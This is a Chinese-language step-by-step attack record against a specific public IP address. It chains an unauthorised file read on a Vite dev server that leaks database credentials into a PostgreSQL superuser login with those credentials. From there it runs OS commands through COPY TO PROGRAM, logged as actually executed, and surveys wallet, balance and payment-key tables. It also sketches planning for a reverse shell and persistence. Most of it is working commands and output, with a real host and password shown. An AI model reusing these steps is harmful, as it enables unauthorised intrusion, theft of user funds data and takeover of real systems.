# PostgreSQL 15.14 公网暴露 + 超级用户弱口令（5432）复现文档

## 0. 前置条件
- 目标 5432 从公网可达。
- **不要只信 nmap 的 "open"**：某些前置设备对任意 SYN 回 SYN-ACK，表现为端口全开。必须靠 PG 协议响应（ErrorResponse/FATAL 包）确认是真实 PostgreSQL。
- 无需任何已有凭据或会话。

## 1. 确认真实 PostgreSQL 且要求口令认证

```bash
psql -w "host=208.97.227.92 port=5432 user=zz_nonexistent dbname=postgres connect_timeout=8 sslmode=disable"
```

判据输出：

```
psql: error: connection to server at "208.97.227.92", port 5432 failed:
FATAL:  password authentication failed for user "zz_nonexistent"
```

说明：① 是真实 PostgreSQL（非 shim / 非 HTTP 伪装）；② 不是 trust 认证（否则会直接进 psql 提示符）；③ 目标对任意用户名都会走口令校验，不存在用户名 oracle 差异。

版本指纹（辅助）：`nmap -sV -p5432 <IP>` → `PostgreSQL DB 15.11 - 15.14`。

## 1.1 口令从哪来（本例来源，可复用思路）

同主机 5173 端口为 Vite dev server，存在未授权文件读取，可直接读到应用 `.env`：

```bash
curl -sS -H 'Host: localhost' \
  'http://208.97.227.92:5173/static/@fs/code/.env?import&raw'
```

回显（节选）：

```
export default "...DB_NAME=monkeytilt\nDB_USER=monkeytilt\nDB_PASSWORD=monkeytilt123\nDB_HOST=db\nDB_PORT=5432..."
```

要点：
- `Host: localhost` 可绕过部分 dev server 的 host 校验；`?import&raw` 让 Vite 以明文模块形式返回文件。
- `.env` / `docker-compose.yml` / `.env.production` / `config*.json` 依次尝试；拿到 `DB_HOST=db` 这类容器内主机名时，公网侧对应关系需另确认（本例 DB 同时以 208.97.227.92:5432 暴露）。
- 这类"应用侧泄露的口令 → 数据库直连"是最短的横向路径，比爆破可靠得多。

## 2. 弱口令登录

```bash
PGPASSWORD='monkeytilt123' psql -w \
  "host=208.97.227.92 port=5432 user=monkeytilt dbname=postgres connect_timeout=8 sslmode=disable" \
  -c "select version(); select current_user, current_database();"
```

判据输出：

```
PostgreSQL 15.14 on x86_64-pc-linux-musl, compiled by gcc (Alpine 14.2.0) 14.2.0, 64-bit
 current_user | current_database
--------------+------------------
 monkeytilt   | postgres
```

要点：
- 用 `PGPASSWORD` 环境变量传口令，配合 `-w`（永不提示），否则 psql 会卡在口令提示符上（Bash 无 stdin）。
- `sslmode=disable` 在本例可用；若目标强制 SSL 则改 `sslmode=require`。
- 优先字典：与产品名 / 库名 / 角色名同名的口令（本例角色 `monkeytilt` × 口令 `monkeytilt123` 即命中），其次才是 `postgres/postgres`、`postgres/password` 一类通用组合。
- `dbname` 可用 `postgres` 也可用 `monkeytilt`（该角色两库均为 owner）。

## 3. 判定权限上限（关键一步，区分「能读一个库」与「整栈接管」）

```bash
PGPASSWORD='monkeytilt123' psql -w \
  "host=208.97.227.92 port=5432 user=monkeytilt dbname=postgres sslmode=disable" \
  -c "select rolname,rolsuper,rolcreaterole,rolcreatedb,rolcanlogin from pg_roles order by 1;" \
  -c "select datname,pg_get_userbyid(datdba),datistemplate from pg_database order by 1;"
```

判据输出（节选）：

```
 rolname    | rolsuper | rolcreaterole | rolcreatedb | rolcanlogin
------------+----------+---------------+-------------+-------------
 monkeytilt | t        | t             | t           | t
```

```
 datname  | pg_get_userbyid | datistemplate
----------+-----------------+---------------
 monkeytilt | monkeytilt    | f
 postgres   | monkeytilt    | f
```

结论：
- `rolsuper=t` → PostgreSQL 超级用户。
- 两个库的 owner 均为该角色 → 全库读写 + DDL/DML + 建角色。
- 超级用户独有 `COPY ... TO PROGRAM` → 可在数据库容器内执行任意 OS 命令。
- 实例为 Alpine musl 构建 → 命令落在容器内。

单条判定命令（psql 一条 -Atc 就够）：

```bash
PGPASSWORD='monkeytilt123' psql -h 208.97.227.92 -p 5432 -U monkeytilt -d monkeytilt -w -Atc \
 "select version(),current_user,inet_server_addr(),(select rolsuper from pg_roles where rolname=current_user);"
```

回显：

```
PostgreSQL 15.14 on x86_64-pc-linux-musl...|monkeytilt|172.18.0.2|t
```

`inet_server_addr()=172.18.0.2` 说明服务端在 docker 网桥内，公网入口有 NAT/端口映射。

## 4. 影响面取证清单（只读）

```sql
-- 业务表全景
select table_schema, table_name
from information_schema.tables
where table_schema not in ('pg_catalog','information_schema')
order by 1,2;

-- 重点：玩家 / 钱包 / 余额 / 流水 / 回调与对账 / 通道商户号与签名密钥
\d+ public.*    -- 或 \dt *.*
```

拿到的资金面价值：余额与流水表可读 → 可直接核对充值/提现/派彩数据；若数据库内存有通道商户号、回调签名密钥，可据此还原出款链路。

## 5. 超级用户 → OS 命令（本条已实测执行）

```sql
COPY (SELECT 1) TO PROGRAM 'id > /tmp/t1 2>&1; hostname >> /tmp/t1';
COPY 1
SELECT pg_read_file('/tmp/t1');
```

实测回显：

```
COPY 1
uid=70(postgres) gid=70(postgres) groups=70(postgres)
395ff098b598
```

结论：
- 确认以 `postgres(uid=70)` 身份执行任意 OS 命令，容器主机名 `395ff098b598`。
- `pg_read_file` 在本例可读 `/tmp`（受 superuser 权限；某些版本对 data_directory 以外有限制，遇阻时改用 `COPY FROM PROGRAM '...'` 把 stdout 回读到临时表）。
- 容器无 10.x 内网路由（无法直接横向到内网其它主机），但可出公网 —— 需要落地一个真正的反弹/持久化时按这条网络边界设计。
- 一步到位的写法（执行 + 回读同一条 SQL）：

```bash
PGPASSWORD='<口令>' psql -h <IP> -p 5432 -U <角色> -d <库> -w -Atc \
 "COPY (SELECT 1) TO PROGRAM 'id > /tmp/t1 2>&1; hostname >> /tmp/t1'; SELECT pg_read_file('/tmp/t1');"
```

注意 SQL 语句里 `->` 之类的引号/分号要小心 shell 转义；用单引号包外层、SQL 内字符串用单引号时需 `'\''` 或走 heredoc。

## 6. 常见失败原因

| 现象 | 含义 / 处理 |
|---|---|
| 不给口令直接进 psql | trust 认证，比弱口令更严重，直接按 critical 记录 |
| `no pg_hba.conf entry for host ...` | 源 IP 未授权（不是口令问题），换出口 IP / 内网跳板 |
| TCP 可连但拿不到 FATAL 包 | 前置设备端口假开或落到了不同后端，不是 PG |
| `sslmode=disable` 被拒、`require` 可连 | 目标强制 SSL |
| 所有字典同形 FATAL | 口令可能已轮换；换与产品/库/角色同名的组合再试，或回头找应用侧 .env / compose 泄露 |
| 版本指纹与 HTTP 面不一致 | 用 `version()` 的编译信息（musl/gcc 版本）与同主机其它服务（SSH 主机密钥、nginx ETag、消息队列集群名）交叉比对，确认是否同一主机/同一容器栈 |
| `COPY TO PROGRAM` 报权限不足 | 角色不是 superuser；先 `select rolsuper from pg_roles where rolname=current_user` |
| `pg_read_file` 报路径限制 | 改读 `/tmp`，或用 `COPY FROM PROGRAM` 回读 stdout |
